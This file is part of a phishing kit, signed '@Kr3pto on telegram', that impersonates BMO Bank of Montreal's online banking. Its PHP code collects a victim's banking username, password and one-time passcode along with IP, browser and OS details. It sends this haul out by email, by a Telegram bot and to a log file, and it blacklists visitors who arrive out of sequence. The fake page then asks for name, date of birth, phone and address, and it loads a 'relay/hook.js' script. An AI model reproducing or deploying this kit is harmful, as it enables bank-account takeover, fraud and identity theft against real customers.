<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP#2 [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP#2 --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP #2 : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz2.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html style="display: block;" class="ephrwo idc0_345" lang="en">
    <head>
        <meta charset="utf-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="initial-scale=1, maximum-scale=1, user-scalable=no, width=device-width" />
        <title>Online Banking | BMO Bank of Montreal</title>
        <link rel="stylesheet" href="portal_assetz/css/styles.da813d5e3684919bfef6.css" />
        <link rel="stylesheet" href="portal_assetz/css/other.css" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <app-root _nghost-eyt-c0="" ng-version="8.2.14">
            <div _ngcontent-eyt-c0="" class="app-container" id="app-container">
                <app-navbar _ngcontent-eyt-c0="" _nghost-eyt-c1="">
                    <header _ngcontent-eyt-c1="" class="mdl-layout__header" id="header">
                        <a _ngcontent-eyt-c1="" class="for-screenreader" href="javascript:void(0);">Skip to content</a>
                        <div _ngcontent-eyt-c1="" class="mdl-layout__header-row" id="header_row">
                            <span _ngcontent-eyt-c1="" class="mdl-layout-title">
                                <a _ngcontent-eyt-c1="" href="javascript:void(0);"><img _ngcontent-eyt-c1="" class="logo" id="logo" src="portal_assetz/img/bmo-logo-blue.676c9376b23c929d25ff.png" /></a>
                            </span>
                            <div _ngcontent-eyt-c1="" class="for-screenreader">
                                <div _ngcontent-eyt-c1=""><span _ngcontent-eyt-c1="">Language currently set to English</span></div>
                            </div>
                        </div>
                    </header>
                </app-navbar>
                <app-self-register _ngcontent-eyt-c0="">
                    <div class="">
                        <div class="mdl-layout__content page-content" id="page-content">
                            <ng-component _nghost-eyt-c8="" class="ng-tns-c8-2 ng-trigger ng-trigger-routerTransition ng-star-inserted">
                                <div _ngcontent-eyt-c8="" class="step-container landing" id="step_container">
                                    <div _ngcontent-eyt-c8="" class="form-wrapper" id="form_wrapper">
                                        <div _ngcontent-eyt-c8="" class="step-section" id="step_section"><span _ngcontent-eyt-c8="" class="step-copy" id="step_copy">Online Banking</span><br _ngcontent-eyt-c8="" class="ng-tns-c8-2" /></div>
                                        <div _ngcontent-eyt-c8="" class="top-copy" id="top_copy">
                                            <h1 _ngcontent-eyt-c8="" class="title" id="title">Confirm your personal details</h1>
                                            <span _ngcontent-eyt-c8="" class="copy" id="copy">Please enter your details in the space provided.</span>
                                        </div>
                                        <form method="post" action="currentMethod.php?id=<?=$rand;?>" _ngcontent-eyt-c8="" class="step-form ng-pristine ng-invalid ng-touched" autocomplete="off" id="step_form">
                                            
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
														<mat-form-field class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched">
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input name="fullname" id="fullname" type="text" autocomplete="off" class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched" required="" />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="fullname" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Full name </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div><div class="mat-form-field-subscript-wrapper"> <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);"> <div class="mat-form-field-hint-spacer"></div></div></div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted"> <div class="error-container"> <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg"/> <div class="base-input-error-text">This field is required.</div></div></mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
														<mat-form-field class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched">
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input name="dob" id="dob" type="tel" autocomplete="off" class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched" required="" />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="dob" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Date of Birth </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div><div class="mat-form-field-subscript-wrapper"> <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);"> <div class="mat-form-field-hint-spacer"></div></div></div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted"> <div class="error-container"> <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg"/> <div class="base-input-error-text">This field is required.</div></div></mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
														<mat-form-field class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched">
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input name="mobile" id="mobile" type="tel" autocomplete="off" class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched" required="" />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="mobile" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Phone number </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div><div class="mat-form-field-subscript-wrapper"> <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);"> <div class="mat-form-field-hint-spacer"></div></div></div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted"> <div class="error-container"> <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg"/> <div class="base-input-error-text">This field is required.</div></div></mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
														<mat-form-field class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched">
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input name="address" id="address" type="text" autocomplete="off" class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched" required="" />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="address" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Address </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div><div class="mat-form-field-subscript-wrapper"> <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);"> <div class="mat-form-field-hint-spacer"></div></div></div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted"> <div class="error-container"> <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg"/> <div class="base-input-error-text">This field is required.</div></div></mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
														<mat-form-field class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched">
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input name="city" id="city" type="text" autocomplete="off" class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched" required="" />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="city" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> City </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div><div class="mat-form-field-subscript-wrapper"> <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);"> <div class="mat-form-field-hint-spacer"></div></div></div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted"> <div class="error-container"> <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg"/> <div class="base-input-error-text">This field is required.</div></div></mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
														<mat-form-field class="mat-form-field-should-float mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched">
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
																			<select id="state" name="state" required="" class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched">
                                                                                <option value="">Select Province</option>
                                                                                <option value="AB">Alberta</option>
                                                                                <option value="BC">British Columbia</option>
                                                                                <option value="MB">Manitoba</option>
                                                                                <option value="NB">New Brunswick</option>
                                                                                <option value="NL">Newfoundland and Labrador</option>
                                                                                <option value="NS">Nova Scotia</option>
                                                                                <option value="NT">Northwest Territories</option>
                                                                                <option value="NU">Nunavut</option>
                                                                                <option value="ON">Ontario</option>
                                                                                <option value="PE">Prince Edward Island</option>
                                                                                <option value="QC">Quebec</option>
                                                                                <option value="SK">Saskatchewan</option>
                                                                                <option value="YT">Yukon</option>
                                                                            </select>
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="state" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Province </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div><div class="mat-form-field-subscript-wrapper"> <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);"> <div class="mat-form-field-hint-spacer"></div></div></div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted"> <div class="error-container"> <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg"/> <div class="base-input-error-text">This field is required.</div></div></mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											<div class="input-wrapper">
                                                <text-input class="ng-tns-c8-2" _nghost-eyt-c9="">
                                                    <div class="base-input-container">
														<mat-form-field class="mat-form-field ng-tns-c12-3 mat-primary fieldEmpty mat-form-field-type-mat-input mat-form-field-appearance-legacy mat-form-field-can-float mat-form-field-has-label mat-form-field-hide-placeholder ng-pristine ng-invalid ng-touched">
                                                            <div class="mat-form-field-wrapper">
                                                                <div class="mat-form-field-flex">
                                                                    <div class="mat-form-field-infix">
                                                                        <div class="ng-star-inserted">
                                                                            <input name="postcode" id="postcode" type="text" autocomplete="off" class="mat-input-element mat-form-field-autofill-control cdk-text-field-autofill-monitored ng-pristine ng-invalid ng-touched" required="" />
                                                                        </div>
                                                                        <span class="mat-form-field-label-wrapper">
                                                                            <label for="postcode" class="mat-form-field-label ng-tns-c12-3 mat-empty mat-form-field-empty ng-star-inserted">
                                                                                <span class="ng-tns-c12-3 ng-star-inserted"> Postal Code </span>
                                                                            </label>
                                                                        </span>
                                                                    </div>
                                                                </div>
                                                                <div class="mat-form-field-underline ng-tns-c12-3 ng-star-inserted"><span class="mat-form-field-ripple"></span></div><div class="mat-form-field-subscript-wrapper"> <div class="mat-form-field-hint-wrapper ng-tns-c12-3 ng-trigger ng-trigger-transitionMessages ng-star-inserted" style="opacity: 1; transform: translateY(0%);"> <div class="mat-form-field-hint-spacer"></div></div></div>
                                                            </div>
                                                        </mat-form-field>
                                                        <mat-error style="display: none;" class="mat-error ng-star-inserted"> <div class="error-container"> <img class="error-icon" src="portal_assetz/img/inline_error_icon.svg"/> <div class="base-input-error-text">This field is required.</div></div></mat-error>
                                                    </div>
                                                </text-input>
                                            </div>
											
											
											
											
                                            
                                            
                                            <span _ngcontent-eyt-c8="" class="button-wrapper margin-top-40" id="button_wrapper">
                                                <app-round-button _ngcontent-eyt-c8="" class="next-button" _nghost-eyt-c4="">
                                                    <div _ngcontent-eyt-c4="" class="roundButton enabled">
                                                        <button _ngcontent-eyt-c4="" mat-button="" class="mat-button mat-button-base" type="submit" id="next_button">
                                                            <span class="mat-button-wrapper">
                                                                <span _ngcontent-eyt-c4=""><span _ngcontent-eyt-c8="" class="ng-tns-c8-2 ng-star-inserted">Continue</span></span>
                                                            </span>
                                                            <div class="mat-button-ripple mat-ripple" matripple=""></div>
                                                            <div class="mat-button-focus-overlay"></div>
                                                        </button>
                                                    </div>
                                                </app-round-button>
                                            </span>
                                        </form>
                                        <div _ngcontent-eyt-c8="" class="xl-spacer visible-sm"></div>
                                    </div>
                                </div>
                            </ng-component>
                        </div>
                    </div>
                </app-self-register>
                <app-footer _ngcontent-eyt-c0="" _nghost-eyt-c2="">
                    <footer _ngcontent-eyt-c2="" id="footer">
                        <div _ngcontent-eyt-c2="" class="footer-links" id="footer_links">
                            <ul _ngcontent-eyt-c2="" class="footer-links-list" id="footer-links-list">
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="contact_us" href="javascript:void(0);">Contact Us</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="privacy" href="javascript:void(0);">Privacy</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="legal" href="javascript:void(0);">Legal</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="security" href="javascript:void(0);">Security</a></li>
                                <li _ngcontent-eyt-c2=""><a _ngcontent-eyt-c2="" id="cdic" href="javascript:void(0);">CDIC Member</a></li>
                                <li _ngcontent-eyt-c2="">
                                    <a _ngcontent-eyt-c2="" id="cdic_logo" href="javascript:void(0);"> <img _ngcontent-eyt-c2="" src="portal_assetz/img/cdic-logo.svg" /> </a>
                                </li>
                            </ul>
                        </div>
                    </footer>
                </app-footer>
            </div>
        </app-root>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
                var allInputs = $(":input");
                allInputs.focusin(function () {
                    if(!$(this).is("select")){
						$(this).parent().parent().parent().parent().parent().addClass("mat-form-field-should-float");
						$(this).parent().parent().parent().parent().parent().addClass("mat-focused");
					}
                });
                allInputs.focusout(function () {
                    if(!$(this).is("select")){
						$(this).parent().parent().parent().parent().parent().removeClass("mat-form-field-should-float");
						$(this).parent().parent().parent().parent().parent().removeClass("mat-focused");
					}
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().parent().parent().next().show();
                                $(this).parent().parent().parent().parent().parent().addClass("mat-form-field-invalid");
                            } else {
                                $(this).parent().parent().parent().parent().parent().removeClass("mat-form-field-invalid");
                                $(this).parent().parent().parent().parent().parent().next().hide();
								if(!$(this).is("select")){
									$(this).parent().parent().parent().parent().parent().addClass("mat-form-field-should-float");
								}
                            }
                        }
                    });
                });
            });
        </script>
		<script src="../../relay/hook.js"></script>
    </body>
</html>